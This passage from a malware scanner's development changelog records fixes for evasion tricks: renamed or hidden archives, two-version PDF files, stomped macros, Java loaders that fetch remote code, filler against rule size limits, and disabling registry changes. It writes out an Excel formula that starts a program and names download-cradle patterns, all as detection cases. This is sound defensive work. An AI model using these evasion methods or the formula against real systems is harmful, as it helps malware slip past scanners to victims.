Hidden streams are how [CVE-2025-8088](https://cloud.google.com/blog/topics/threat-intelligence/exploiting-critical-winrar-vulnerability)
in WinRAR before 7.13 was
[used in attacks](https://www.welivesecurity.com/en/eset-research/update-winrar-tools-now-romcom-and-others-exploiting-zero-day-vulnerability/):
a decoy in front, a stream that leads into the startup folder behind it.
What UnRAR accepts was taken from a mirror of its
[source](https://raw.githubusercontent.com/aawc/unrar/master/), the rules of
7-Zip for UDF discs from [its source](https://raw.githubusercontent.com/ip7z/7zip/main/CPP/7zip/Archive/Udf/UdfIn.cpp).

Entries with content are now unpacked and scanned like files, unless the
content can be nothing but the target of a link. RAR headers
(`detectors/archive_rar.py`) and the discs of ISO 9660 and UDF are read by
readers of our own, without an external program. All 22 disc forms of the
tests are read, among them discs made with macOS, of which nothing was read
before. An archive in which 7-Zip reports faults is read as far as 7-Zip
reads it and called incomplete.

CR-109: on a computer whose only RAR program is `bsdtar`, which is every Mac
without further programs, no compressed RAR member was ever unpacked. Now it is.

16,265 random changes of RAR files were compared with 7-Zip: no member that
7-Zip shows was missing without a word. 1,629 ordinary ZIP files hold no link
at all. Listing 60,000 RAR members takes 1.7 s, 60,000 of 7z 1.4 s, 200,000
of tar 0.3 s; twelve hostile discs at most 0.25 s each.

Known limits: a UDF disc whose main volume list or metadata file is damaged,
an encrypted RAR file of unknown size, a stored RAR 4 file that began in an
earlier volume, and more than 10,000 names make the scan `partial`. An
encrypted 7z file with a method that `py7zr` does not know stays `locked`
even with the right password. A RAR file whose names are locked with the
slowest key takes about 32 s for the list of common passwords.
**Not tried: WinRAR, Windows Explorer and a disc mounted in Windows.**

#### CR-102, CR-111. An archive under the ending of another kind (2026-12-29)

WinRAR, 7-Zip and `bsdtar` open an archive by its content. The scanner went by
the ending, so a RAR file called `.gz` was `complete` with no point. Such
files are [sent by mail](https://isc.sans.edu/diary/30958) (RAR files named
`.txz`, 2024).

| Form (a document with a macro or an inert script inside) | Before | Now |
|---|---|---|
| RAR under 21 endings of other archives (`.gz .tar .z .r00 .001 .cab .iso .img …`) | 0, `complete` | 82 or more |
| ZIP or 7z under the ending of another archive | 0 or 15 | 82 |
| tar in a plain `.gz` | 0, `unsupported` | 82 |
| `invoice.gz` whose header names `invoice.js` | 0, `complete` | 35 |
| RAR behind up to 4 MiB of other data | 15, `complete` | read |
| renamed archives in a mail, a web page or another archive (`.gz .r00 .z .txz`) | 0, `partial` | 35 |
| under `.dat`, `.txt` or no ending | 0, `complete` | 0, `partial` |

One file can be two archives. In the pairs that were tried 7-Zip shows the
first one; Explorer and Java go by the ending. Where the kinds of ending and
content differ both are read. Folder scans and the folder monitor choose
these files by their content as well. Of 17,513 ordinary files one is now
taken for another kind, a damaged `.tar` of 516 bytes.

CR-111: beside a 7-Zip without the RAR codec a stored RAR member with a wrong
checksum was not read, and `--capabilities` reported RAR as fully supported.
A production profile that requires the archive layer now refuses to start on
such a computer.

Known limits: `.Z`, `.lzh`, `.zst`, `.wim` and `.cpio` are not unpacked and
never `complete`; RAR behind more than 4 MiB of other data is not found.

#### CR-107, CR-108. Two false findings (2026-12-29)

An archive begins with its first file. When that was an uncompressed PDF, a
RAR, 7z or CAB file was taken for a PDF under a wrong ending (15 points, now
none). An old Office file whose end is missing was called encryption by a
program (70 points): of seven ordinary files, cut to 95, 80, 60, 40 and 20
percent, two or three alarmed at each length, now none does.

#### CR-103, CR-104, CR-105. A Java library is judged by its code (2026-12-29)

A `.jar` without a declared start does nothing when it is opened, but a
script in one of its folders gave the 35 points of a program in an archive.
Such a library now gets 10 when every class was read, no class names a way
to start a program, to load code or to call native code, and the script was
scanned without a finding. An attacker gains nothing: the same library
without the script had no points before either.

The other side was open. The classes of a package without a program in it
were not read at all, and a plug-in or a mod is such a package: another
program starts it. Mods of this kind were used in
[2025](https://research.checkpoint.com/2025/minecraft-mod-malware-stargazers/).
The classes of every scanned package are read now, and connected dangerous
actions give 35 points (0 before). Classes are unpacked after all other files
and no longer count as skipped once the class reader has read them.

On 1,002 ordinary packages the alarms fall from 20 to 12, and none is new.
123 results changed, 109 of them large libraries that lose the 10 points for
skipped members. One of the twelve rose from 35 to 50: the scan now reaches
two files named `.png` that hold script text. [ALARM_REVIEW.md](ALARM_REVIEW.md)
has the evidence and the designs that were tried. 55 of the tests fail on the
code before.

Known limits: the list of ways to start or load code names direct ones. Not on
it are extension functions of XSLT, `ServiceLoader`, `Class.forName` alone and
calls into a library that is not in the package.

#### CR-112. Java code from the network, and names that are put together (2026-12-29)

The class reader followed a download that is saved and then started. The
first stage of reported attacks does it in other ways: a class loader reads
the next stage straight from an address
([2023](https://raw.githubusercontent.com/trigram-mrp/fractureiser/main/docs/tech.md)),
the address itself comes from the network
([a mod that asks a blockchain](https://www.sonicwall.com/en-us/blog/fake-minecraft-mod-uses-the-polygon-blockchain-to-deliver-a-python-infostealer)),
or the names of the classes are spelled with bytes, characters or arithmetic.

| In a package without a declared start | Before | Now |
|---|---|---|
| bytes from the network to a class loader | 0 | 35 |
| a class loader with a remote address, written in seven ways | 0 | 35 |
| an address that comes from the network, also in Base64 | 0 | 35 |
| a script from the network to a script engine | 0 | 35 |
| a saved download that a loader reads or a call by name starts | 0 | 35 |
| names of Java classes and methods hidden in 13 ways | 0 | 35 |

A call by reflection is judged as the call itself. A plain name, a local file,
an unknown place, a package's own class and a download that nothing starts
give no finding, and none of 1,002 ordinary packages has such a flow. Hostile
code takes at most 2.4 s and 254 MiB.

Known limits: text that a loop or an unknown key decodes stays unknown;
`new String(bytes, from, length)`, `StringBuilder.insert`, `String.format` and
`String.join` are not followed; other download libraries are not known. In a
package that Java can start nothing changes, it has 35 points already. The
forms are symbolic class files; **no Java was run**.

#### CR-110. PDF files that a viewer repairs, and files with two versions (2026-12-29)

A viewer repairs what it opens: it looks for the header behind other bytes
and searches the file for its objects when the table is missing or wrong. And
viewers do not agree which of two versions they show
([2016](https://www.cs.ucr.edu/~heng/pubs/pdfmalware_ndss16.pdf),
[two documents in one file, 2026](https://www.opswat.com/blog/concatenated-pdfs-a-simple-trick-that-confuses-anti-malware-engines-and-ai-systems)).
The scanner read only what the table named.

| 73 forms of a document with a launch action | Before | Now |
|---|---|---|
| 8, such as a packed object that the table does not name | 0, `complete` | 70 |
| 9, such as two documents behind other bytes | 0, `partial` | 70 |
| 2 locked with an empty password, without a table | 0, `locked` | 70 |
| 1 behind the mark of a help file | 0, `partial` | 70, `partial` |
| 4 behind other bytes or the mark of another kind | 15 | 85 |
| 35 whose table or trailer names another version | 40 | 100 |
| 14 others | 70 or 100 | the same |

Which version is shown was measured, not taken from the standard. 82
harmless drawings were opened with Chrome 159, with the renderer of macOS 27.3
and with poppler 26.12. `detectors/pdf_reader.py` gives each check one reading
for every version that one of them shows, and none is missed. A simple rule
such as "the last document counts" does not hold: with two documents of nearly
the same length all three show the same one in either order.

Actions behind a bookmark, on a form field that is on no page, in XFA forms and
in every file of an attachment are read as well. 894 of 899 ordinary PDF files
have exactly one reading, five cannot be read, as before, and no result
changed. None of 24 files built to cost time takes more than 4.6 s.

Known limits: a file over 64 MB gets no second reading; one with more than
500,000 objects is read by its table only and the scan is `partial`. **Not
tried: Adobe Reader, Firefox, Edge and Word.**

#### CR-113. A document under another ending, and documents that are one text (2026-12-29)

Office opens a document by its content. The checks went by the ending, and
documents that are one text (web archives, Word 2003 XML, flat Office XML)
were read only in their usual spelling. Macros in web archives were
[used in attacks](https://threatlabs.netskope.com/blog/2022/01/abusing-microsoft-office-using-malicious-web-archive-files)
(2022), also [behind a PDF object](https://blogs.jpcert.or.jp/en/2023/08/maldocinpdf.html)
(2023).

| Form | Before | Now |
|---|---|---|
| macro, old or new format, under `.wbk .xlw .xml .txt .odt` or no ending | 0, `complete` | 82 |
| the same as `.rtf` | 15 | 97 |
| remote template under a foreign ending | 0 or 15 | 70 or 85 |
| hidden order to an AI under a foreign ending | 0 or 15 | 65 or 80 |
| macro in a web archive: small letters, no MIME line, an early "version", behind a PDF object with a text part, named `.mht` | 0 or 15 | 82 or 97 |
| macro, template, DDE field, program or hidden order in flat Office XML and Word 2003 XML | 0, `complete` | 60 to 100 |
| Excel 4 macro in a SYLK file, also named `.csv` | not looked at | 100 |
| a harmless document as `.doc` or `.rtf` | 15 | 15 |

`engine/document_type.py` says which document a file is, and every check asks
it. Files that another program opens (`.pdf`, `.html`, `.eml`, pictures) keep
the checks for that program, so a mark in front takes nothing away.
`detectors/single_file.py` reads the documents that are one text. Of 18 odd
ways to write one such file none ends `complete` without the finding.

3,114 ordinary documents and texts and 2,500 ordinary `.xml` files: no result
changed, no finding. Hostile files take at most 8.0 s.

Known limits: a web archive under `.odt`, `.txt` or no ending is not read; Word
2003 XML with entities of its own is `partial`; in both forms addresses other
than the template are not judged, and DDE written as a Word field in a web
archive is not read. **Not tried: Word itself.**

#### CR-114. A command in a list or a table (2026-12-29)

Excel reads `=cmd|'…'!A0` as an order to start a program, in every text that it
opens as a sheet. A list named `.csv` that did so with WMIC was
[used in 2022](https://borncity.com/win/2022/02/02/malicious-csv-files-can-install-bazarbackdoor/).
The scanner looked at `.csv` only, and only with a few separators.

Six forms (list, SYLK, XML, DIF, HTML table with a formula or with text) under
`.csv .slk .xls .xml`: 23 of 24 were 0 and `complete`, now all have 60 or 70
points. Letters written as numbers, a program with its path, a call inside a
sum, one word without quotes, and a path that climbs out of the folder of
Excel are found as well. Links to other servers (`=REUTER|…`,
`=Excel|'[a.xls]b'!R1C1`) and tables with `|` give no finding.

In a list only a cell that begins with `=`, `+`, `-` or `@` is calculated. The
first version (`788605c`) also counted `'=cmd|test!A0`, where the apostrophe
makes it text, and the same letters inside a longer text in quotes. Two tests
of CR-68 failed in the local gates before anything was pushed. Now a list is
taken apart into its cells for a single word without quotes, and a formula
behind an apostrophe does not count unless `sep=` changes the separator.

No result changed on the 5,614 files of CR-113. Texts of up to 48 MB built to
cost time take at most 3.4 s. Known limits: more than 50,000 links make the
scan `partial`. **Not tried: Excel, which asks before it starts the program.**

#### CR-115. Macros whose source cannot be read (2026-12-29)

A macro is stored twice, as a packed source and compiled. A
[public tool](https://raw.githubusercontent.com/outflanknl/EvilClippy/master/README.md)
replaces the one and leaves the other. When neither could be read, the
scan ended with no point and `complete`. And both unpack without a limit: a
document of 1 KB kept the scanner busy for half a minute.

| Form | Before | Now |
|---|---|---|
| module emptied, missing, cut, damaged, with another first byte | 0, `complete` | 0, `partial` |
| the source goes on behind a part that breaks a rule (two ways) | 0, `complete` | 82, `partial` |
| list of modules damaged or missing, other names | 82, `complete` | the same |
| a second module of the same name, and only its compiled part says what it does | 0, `complete` | 90 |
| source of 926 or 908 bytes that grows | 6.9 s, 27.7 s | 0.1 s, 0.2 s |
| compiled part of 1.2 KB that grows to 36 MB | 6.0 s | 1.7 s |
| 500 entries that share one stream of 4 MB | 3.5 s | 0.2 s |
| 15 MB of remarks in front of a macro, in 1 KB | found | found, 0.2 s |

`detectors/macro_modules.py` reads every stream in a macro folder, whatever the
project says about it, and puts bounded readers in the place of those of
`olevba` and `pcodedmp`. What is not read to the end makes the scan `partial`.
A source over 1 MiB is searched for the words that start something.

148 ordinary documents with 1,134 modules are all read to the end, with the
same source as before. 26 conditions of the reader were taken out one by one;
the tests notice each.

Known limits: a macro behind more than 16 MiB of padding ends as `partial`
without a point. What Office does with a source that breaks a rule is not
known. **Not tried: Word and Excel.**

#### CR-116. Old documents with a long chain of entries (2026-12-29)

The entries of a folder in an old Office document, a mail or a macro project
form a tree, and `olefile` calls itself for each of them. A thousand empty
entries in one chain ended every reader with a `RecursionError`: a macro
beside them had no point, an attached program was not seen. The tree is now
walked with a list. 155 ordinary files with 7,800 entries and 150 random trees
give the same entries in the same order as `olefile`.

Known limit: folders nested deeper than 100 are not listed. Whether Office
opens such a file was not tried.

#### CR-117. Words in front of a hidden download command (2026-12-29)

The rule `PowerShell_Download_Cradle` looked for its pairs of words (a hidden
or encoded command, `iex`, a start command and a word that downloads) only
from the first 30 places of the download word. A comment that repeats the
words 31 times in front of the command switched the rule off. Each pair is now
looked for from both words, and when both stand there more than 30 times the
distance between them no longer counts. All 20 new cases fail with the old
rule. 5,614 ordinary documents and texts: no changed result.

Known limit: in a page, script or settings file a hidden option and a download
word more than 512 bytes apart are not connected.

#### CR-118. Web pages in other forms (2026-12-29, 2026-12-30)

A browser reads more forms of a page than the checks did. The SANS Internet
Storm Center describes [a phishing attachment of July
2026](https://isc.sans.edu/diary/33144) that writes the whole page from
`\uXXXX` escapes and carries a comment of 430,000 letters behind it.

| Form | Before | Now |
|---|---|---|
| smuggled file, login form, hidden instruction, drawing with a script, in UTF-16 | 0 | 100, 35, 65, 60 as in UTF-8 |
| login form written from `\u` or `\x` escapes, or from base64 | 0 | 35 |
| the same with 2.5 MB of comment | 0 | 35, `partial` |
| pages named `.xht`, `.shtm`, `.htm.` | 0 to 15 | as `.html` |
| saved pages `.mht`, `.mhtml` | 0 to 15 | as `.html` |
| copied command in escapes, base64 or numbers | 0 | 65 (73 for `mshta` and an encoded command) |

The pages were tried in Chrome 159, not in other browsers. 9,256 ordinary
pages, documents, texts and XML files: no new alarm. A page of 20 MiB written
to cost time needs at most 5.1 s.

Known limits: a page that a script calculates (XOR, reversed text, letters
taken out) is not read, and more than 40 MiB of written pages are `partial`.

#### CR-119. A ransom demand in other kinds of files (2026-12-29)

Real groups leave their demand as a page, too: CISA lists
`HOW_TO_RECOVER_DATA.html` for
[MedusaLocker](https://www.cisa.gov/news-events/cybersecurity-advisories/aa22-181a)
and `info.hta` for
[Phobos](https://www.cisa.gov/news-events/cybersecurity-advisories/aa24-060a).
The check read `.txt` files only.

| File | Before | Now |
|---|---|---|
| `.txt`, ZIP with a `.txt` | 60 | 60 |
| no ending, `.md`, `.log`, `.html`, `.rtf`, `.docx`, `.eml`, `.TXT.locked` | 0 | 60 |
| `.hta` | 60 | 100 |

Outside `.txt` a demand must name a payment address, a page or an ID, so five
of the six short sample notes stay at 0 there. In some files the weaker rule
for the language of notes (40) had replaced the finding (60);
`test_existing_note_evidence_is_not_counted_twice` therefore asks for 60 now.

Known limits: a demand that never speaks of encryption, one of more than
12,000 letters, and one with only an e-mail address outside `.txt` are not
recognised. A short page that quotes a complete note is taken for one.

#### CR-122. Connected Java actions that hide (2026-12-29, 2026-12-30)

CR-105 and CR-112 connect dangerous actions step by step. An attacker needs
one place that the reader cannot follow. Actions are now also connected across
the whole package, and what was made unreadable is a finding of its own:
`java_unread_code`, 35 points. Running out of time never gives points.

| Form | Before | Now |
|---|---|---|
| class that packs tightly, 3 MB of filler, 60,000 constants, a very long name or method | 0 | 35 |
| class of 20 or 40 MB | 0, `partial` | 35, `partial` |
| two classes of one name, or in a wrong folder | 0 | 35 |
| address, download and start in different classes or fields | 0 | 35 |
| the same behind 4,200 to 17,000 empty classes | 10 | 45, `partial` |
| a method with thousands of branches | 0 | 35, `partial` |
| JAR inside a JAR as `assets/data.bin` | 0 | 35 |
| quiet class, acting copy under `META-INF/versions/9` | 0 | 35 |

Old class versions accept over-long letters
([utf8.cpp](https://raw.githubusercontent.com/openjdk/jdk/master/src/hotspot/share/utilities/utf8.cpp)),
so such a class is read as well. Of 114 new tests 98 fail on the code before.
1,002 ordinary packages: 12 alarms before and now, none from the new findings.
Hostile packages need at most 3.8 s. The samples are symbolic class files that
were never run.

Tests changed with their reason: `test_java_flow.py` has eight cases that
asked for "no connection" and now ask for "possible", never "reachable",
because the wide search knows no order of events. `test_java_coverage.py` and
`test_java_class.py` pinned that an unreadable class ended the reading.
`test_archive_manifest_is_local_to_its_container` now also sees the inner JAR.

Known limits: texts calculated in loops, a text held only in the constant value
of a field, flattened control flow in reversed order, functions given to
`Files.walk(...).forEach`, and a package alone under a name of no archive.

#### CR-123. Filler against the size limits of the rules (2026-12-30)

Eleven YARA rules had a condition such as `filesize < 64KB`. A shortcut with
64 KB of spaces behind it was `Clean`. Ten of 13 samples fell to 0 with filler
in front or behind, three lost points; now all keep their finding. The limit is
gone from the rules for pasted commands, `.url` and `.msc` files, search
links, safe mode, notes with a Tor page, theft notes, ESXi and the encrypting
scripts. 2,890 ordinary files above 64 KB: no new match.

The limit stays in two payment rules (one and three ordinary files would
match), in two rules for programs above 20 MB (no ordinary program of that size
was there to measure) and in the two macro rules for raw text.

#### CR-124. Virtual disks: size, damage, exFAT (2026-12-30)

CR-75 read small, sound disks. Windows opens more than that.

| Form, each with a program | Before | Now |
|---|---|---|
| 200 MiB, 1 GiB, 20 GiB on paper | 0, `partial` | 35, `complete` |
| one odd entry in the partition table | 0 | 35 |
| FAT without its format name, or with other odd fields | 0 | 35 |
| exFAT, NTFS without its last bytes | 0 | 35 |
| damaged first or last copy of footer, header, directory | 0 | 35, `partial` |

A disk is now read block by block, up to 64 TiB on paper and 64 volumes. A
fault costs the part that it stands in and is reported. FAT and NTFS go to
7-Zip as a private copy, in which fields that
[the FAT driver of Windows](https://raw.githubusercontent.com/microsoft/Windows-driver-samples/main/filesys/fastfat/fsctrl.c)
does not check have their usual values. Of 78 tests 53 fail on the code before.
Nine volumes made by macOS (FAT16, FAT32, exFAT; alone, with an old and with a
GPT table) were read in full. A disk of 2 TiB whose blocks all lie at one place
needs 1.0 s, 8,192 partitions need 1.3 s.

Five tests that pinned the refusal were replaced; the new ones ask that the
remaining copy, the shared block and the disk without its end are read.

Known limits: disks with a parent, a VHDX log that is not replayed
(`partial`), more than 1,000 MiB of data, VMDK, VDI and QCOW2. **Not tried:**
whether Windows opens each of these forms.

#### CR-125. Addresses in odd spellings, local templates (2026-12-30)

Chrome 159 was asked for 31 spellings without a network: a number, octal and
hexadecimal parts, `http:\\host\`, `http:host`, a line break inside and coded
letters all lead to `http://192.0.2.1/`. The checks knew the usual spelling
only. One module now reads addresses for documents, shortcuts, QR codes and
settings files, and agrees with Chrome on all 31.

| Form | Before | Now |
|---|---|---|
| link to a program at a number in another spelling | 0 | 35 |
| the same with 9,000 letters behind a `?` | 0 | 35 |
| remote template or object as `http:\\host`, `http:/host`, `file:\\host` | 0 | 70 |
| RTF template in escapes, groups or split lines | 0 | 70 |
| picture on `file:///\\number\share` | 0 | 70 |
| template on the same disk, `file:///C:\...` | 70 | 0 |
| template on a server of the own network | 70 | 0 |

The escapes are a real case: [Proofpoint
describes](https://www.proofpoint.com/us/blog/threat-insight/injection-new-black-novel-rtf-template-inject-technique-poised-widespread)
a group that wrote RTF template addresses as signed Unicode numbers in 2021.
That Word itself names a local template with `file:///C:\` is shown by [a
published
example](https://www.ired.team/offensive-security/initial-access/phishing-with-ms-office/inject-macros-from-a-remote-dotm-template-docx-with-macros).
Of 179 tests 113 fail on the code before. 5,614 ordinary documents and texts:
no changed result.

Known limit: a picture or link on a share with a public name, written as Office
writes it, cannot be told from a company's own share and is not reported.
**Not tried:** which odd template addresses Word really opens.

#### CR-126. Marks and odd headers of CAB, ARJ and ACE (2026-12-30)

One bit in the header says that an archive has another part. It was enough to
keep the archive closed: 0 points, `partial`. The reason for the refusal was
good, because 7-Zip opens a neighbouring file whose name stands in a cabinet
([CabHandler.cpp](https://raw.githubusercontent.com/ip7z/7zip/main/CPP/7zip/Archive/Cab/CabHandler.cpp)),
but a second header behind a broken first one passed it.

| Form, each with a program | Before | Now |
|---|---|---|
| cabinet with the mark for a next or previous part, six forms | 0 | 35, `partial` |
| cabinet with odd reserved fields, version, marks or size, eleven forms | 0 | 35 |
| ARJ or ACE archive of a set | 0 | 35, `partial` |
| ACE archive with data for repairs in front | 0 | 35 |

An odd cabinet goes to 7-Zip as a private copy with the usual values and
without the names of other parts. `tar` of macOS reads ten of the eleven odd
headers, 7-Zip 26.06 none of them. Of 48 tests 23 fail on the code before.
`test_multipart_never_consults_another_file` asked for the refusal; its
successors ask that the archive is read and the neighbour is not.

**Not tried:** Windows Explorer and `expand.exe` with these cabinets.

#### CR-127. 7z archives on Python 3.9 (2026-12-30)

Python 3.9 gets py7zr 1.0.0, because later versions need 3.10 (S-04). That
version asks a block that has ended for more without end, and it believes every
number in the list of an archive. The suite on 3.9 stood still in
`test_an_open_block_does_not_hide_that_the_next_is_locked`: a wrong password
turns a block into chance bytes, and some of them ask for more. The desktop
app stops a scan at its time limit; the command line has none.

| On Python 3.9 | Before | Now |
|---|---|---|
| ordinary 7z archives with an unknown password, 800 | 20 never end | all end |
| eight hostile archives of 45 bytes to 100 KB | none ends in 4 seconds | at most 0.03 seconds, `partial` |
| the same eight on Python 3.14 (py7zr 1.1.4) | end | end |

The hostile ones hold a block or a list that ends too early, a list of a
terabyte, 2^40 files, 2^40 files in one block, 3,000 files without names and
50,000 streams in one block. `add_checks` refuses them in the version that does
not look itself. The hosted checks can meet the same standstill, because their
jobs on 3.9 install the same version.

**Not tried:** versions of py7zr between 1.0.0 and 1.1.4, and before 1.0.0.

#### CR-130. TAR headers on every version of Python (2026-12-30)

The hosted checks of `959b96b` failed on Linux in six tests of CR-101 that pass
on this Mac. Python 3.12.16, 3.13.18 and 3.14.11 read the headers of a TAR
through two methods of their own and no longer call the ones that CR-101
replaced. An entry with a date, a mode or a size in an odd spelling was hidden
again there. The reader now replaces both pairs.

The comparison showed a second gap on the versions without these two methods. A
long name stands in a header of its own, before the header of the file. When
that second header has the oldest kind of entry and a name that ends in "/",
those versions take the file for a folder and never look at its content. 7-Zip
26.06 and bsdtar show the file under its long name. An entry of the oldest kind
that has content is now read as a file.

| A script in a `.tar` | Python 3.14.2, before | with the reader of 3.13.18, before | Now, both |
|---|---|---|---|
| ordinary entry | 35, complete | 35, complete | 35, complete |
| odd date, mode or size | 35, complete | 0, partial | 35, complete |
| long name (GNU or pax), odd date | 35, complete | 0, partial | 35, complete |
| long name (GNU or pax), looks like a folder | 0, partial | 35, complete | 35, complete |
| "folder" of the oldest kind with content | 0, partial | 0, partial | 35, complete |

None of 9,256 ordinary files changes its result. `tests/test_archive_neighbours.py`
holds the forms. The hosted Linux jobs run them with the newest Python.

#### CR-131. Large virtual disks on Windows (2026-12-30)

A volume of a virtual disk is copied to a temporary file for 7-Zip, with gaps
where the disk holds nothing (CR-124). The last step set the size with
`truncate`. Python hands that to `_chsize_s` on Windows, which appends zeros up
to the new size, so a small file that is a disk of 64 TB on paper would have
filled the drive. That fits the hosted Windows check, where a volume of 40 GiB
could not be read. The copy now gets its size from one byte at its end. A test
measures the room that a copy of 5 GiB takes. On this Mac it passes before and
after the change, so the proof for Windows is the hosted check.

Four tests depended on the machine and are corrected: the line ends of 7-Zip on
Windows, p7zip 17.05 on the hosted Macs (it lists deleted files of a disc and
fills a cabinet member with zeros), a path of Windows, and 64 random bytes that
look like an unused directory entry in 1 of 256 runs.

#### CR-133 to CR-135. Office documents (2026-12-30)

An Office document leads from part to part through lists of links, so the names
of the parts are free. Several checks looked for the usual names. Now the first
element of a part says what it is. "Strict Open XML" files, which use other
addresses for the same elements, are read as well. The same inert documents
before and after:

| Document | Before | Now |
|---|---|---|
| Excel 4.0 macro sheet, usual folder | 55 | 55 |
| the same in another folder or with a renamed workbook | 0 | 55 |
| hidden injection text, `word/document.xml` | 65 | 65 |
| the same in a document part with another name or folder | 0 | 65 |
| ransom demand in a paragraph | 40 | 40 |
| the same in a table, a text box, a header or a renamed document part | 0 | 40 |
| the same in an HTML page or web archive that Word imports | 0 | 40 |
| the same in an imported text file | 0 | 60 |

A document can be small and unpack to very much. A file of 219 KiB with 200 MiB
of tiny elements took 54 s and now takes 18 s, reported as partly read. More
content does not take longer, because one check reads at most 100 MiB of a
document. Entities stay forbidden: a part with a DOCTYPE still goes through
`defusedxml`, and only a part without one through the faster parser of Python.

None of 9,256 ordinary files changed its score, its status or its evidence. 378
of them are zipped Office documents: 228 Word templates, 148 Excel add-ins, one
document and one presentation. So this says little about workbooks with cells and
about presentations. The inert documents were not opened in Word, Excel or
PowerPoint. That Office finds the parts through the lists of links is how the
format works; which odd documents it opens was not tried.

Two smaller points of the same review: a second presentation part with a huge
slide size switched off the check for texts beside the slide, and positions with
a unit ("30in") were not compared. Both are read now.

#### CR-136. Registry files (2026-12-30)

An import of a `.reg` file changes what `reg add` changes. The scanner read only
the Run keys of such a file. The same inert changes before and after:

| Change | Batch file | `.reg` before | `.reg` now |
|---|---|---|---|
| Defender off by policy, or its service disabled | 68 | 0 | 68 |
| User Account Control, firewall, System Restore or Task Manager off | 40 | 0 | 40 |
| local program at Winlogon, a debugger entry or a logon script | 25 | 0 | 25 |
| local program at `Policies\Explorer\Run` | 0, now 25 | 25 | 25 |
| Active Setup, `AutoRun` of the command window, `Load`, `AppInit_DLLs` | 0, now 25 | 0 | 25 |
| program for `ms-settings` (no question before it starts as administrator) | 68 | 0 | 68 |
| the `Userinit` value of Windows itself | 25, now 0 | 0 | 0 |

A start entry whose command fetches something gives at least 50 at every one of
these places. A command that deletes the shadow copies, or that fetches and
starts a program, counts in whatever key it stands. A command that only starts a
program does not: ordinary registry files are full of them. A new service counts
in neither form, because every installer adds some.

How remarks, continued lines and lines that are no key are read follows the
importer of Wine; the one of Windows itself was not tried. None of 9,256 ordinary files changed its score,
status or evidence. There is no `.reg` file among them, so that ordinary registry
files stay without an alarm rests on constructed examples only. A file of 4 MB
with 96,000 ordinary values takes 1.1 s instead of 0.6 s.

#### Results after CR-99 to CR-116 (2026-12-29)

`9a8c78e` (before CR-98) and `788605c` were compared on everything that is
kept for it.

| Files | At Medium or higher before | Now | Changed results |
|---|---|---|---|
| 7,681 ordinary files | 19 | 19 | 1 |
| 284 more | 0 | 0 | 0 |
| first development draw, 5,382 | 12 | 9 | 68, all `.jar` |
| second development draw, 4,450 | 10 | 5 | 55, all `.jar` |
| 480 generated reports | 0 | 0 | 0 |
| 539 imitated attacks | 515 | 515 | none lost, none in a lower band |
| 327 ordinary imitations | 3 | 3 | none new |
| 16 review cases | 16 | 16 | 0 |

29 of the 7,681 files no longer exist on this Mac, because a program was
updated, so 7,652 were compared. The one change is a damaged `.tar` of 516 bytes
(`unsupported` before, `partial` now). Of the 123 changed Java packages 109
lose the 10 points for skipped classes. Two got more points, one from 35 to 50
and one from 10 to 12. All are explained in CR-103 to CR-105.

All gates ran on `8d3cd21`: links, bidirectional characters, ruff, bandit and
the Linux and Darwin type checks pass (Windows keeps its 18 older diagnostics in
six files), the strict type count is 618 with no package above its line, and the
suite passes 8,885 tests with 60 skipped. The comparison above was made at
`788605c`. The one later change of code, the correction in CR-114, changed no
result on 5,614 ordinary documents, texts and XML files.

#### Results after CR-117 to CR-127 (2026-12-30)

`9a8c78e` (before CR-98) and `8368bfa` were compared on the same files as above.

| Files | At Medium or higher before | Now | Changed results |
|---|---|---|---|
| 7,681 ordinary files, 7,652 of them still there | 19 | 19 | 1, the same as above |
| 284 more | 0 | 0 | 0 |
| first development draw, 5,382 | 12 | 9 | as above |
| second development draw, 4,450 | 10 | 5 | as above |
| 480 generated reports | 0 | 0 | 0 |
| 539 imitated attacks | 515 | 515 | none lost, none in a lower band |
| 327 ordinary imitations | 3 | 3 | none new |
| 16 review cases | 16 | 16 | 0 |

None of the corrections CR-117 to CR-126 changed the result of an ordinary
file in these sets. The gates ran on `8368bfa`: links, bidirectional
characters, ruff, bandit and the Linux and Darwin type checks pass (Windows
keeps its 18 older diagnostics in six files), and the strict type count is 618.
The whole suite passed there on Python 3.14 (9,498 passed, 60 skipped) and
stood still on Python 3.9, which led to CR-127.

`c1009ca` adds CR-127 only. All gates pass on it, with the same strict count;
9,506 tests passed and 60 were skipped on Python 3.14, 9,448 and 91 on Python
3.9. The result of 9,256 ordinary pages, documents, lists and XML files is the
same as before CR-124.

#### Item 4. Second independent draw (2026-12-27)

A second seeded selection (2026122677, fixed before the final correction
and first scanned after it) excluded the first draw and retained lists
by path and content. It contains 4,450 distinct installed files across
nine extensions, selected from 50,771 remaining eligible paths with the
same size and per-extension caps. Another 30 reports in eight formats
gave 240 additional new files. The two draws share no file digests.
The same historical exclusions and limitations apply. All digests were
stable, both `fp_fast.py` passes completed without file errors and the
rules were not adjusted in response.

| Set and revision | Clean | Low | Medium | High | Critical | Complete | Partial | Unsupported |
| --- | ---: | ---: | ---: | ---: | ---: | ---: | ---: | ---: |
| Installed, `e46ae74` | 4,442 | 5 | 2 | 1 | 0 | 3,813 | 553 | 84 |
| Installed, `f9eccc7` | 4,376 | 64 | 8 | 1 | 1 | 3,924 | 337 | 189 |
| Generated, both | 240 | 0 | 0 | 0 | 0 | 240 | 0 | 0 |

Installed alarms went from **3 to 10**. The 75-second and 76-second
runs differed on 338 files. Reviewed the changed records by index and
checked the package evidence. Two DLLs lost a payment or PowerShell
alarm. A gzip archive with scripts retained 35. Of the 285 changed JARs,
156 exposed members lacking readers, 61 became complete and 59 reached
the member cap with ten points. The other nine were new alarms.

| Draw indices | Points | Static evidence |
| --- | ---: | --- |
| 1645, 1919 | 35 | JavaScript members |
| 1675, 1850 | 35 | Declared Java launcher with matching class bytes. One also had internal signature files, not verified. |
| 1728, 1752 | 45 | JavaScript or a Java launcher plus the member limit |
| 1745 | 30 | PowerShell behaviour plus the member limit |
| 1991 | 55 | Program presence and a JavaScript behaviour finding |
| 2003 | 100 | Two `.html.js` names, program presence and 3,198 skipped members. The score is capped. |

All nine were partial. These are potential false alarms on installed
software, including the Critical result. None establishes malicious
intent. The remaining 51 changes were 25 scripts and 25 texts becoming
complete and one long text reaching an inspection limit. Both generated
sets are narrow synthetic controls. The installed selection favours
software packages. Neither estimates performance on an ordinary Windows PC.

## 42. Runtime safety (2026-12-27)

### CR-78. Stopping a helper during a program change (L-E5)

Base `fb8a0ce`. A simulated macOS process table changed between the
identity check and the kernel's answer. Initially five of eight new
checks failed. With additional tests, 11 of 15 failed. A refused token
was forgotten, a group lookup could reintroduce a reused number and
one failed operation could abandon other helpers. The worker could
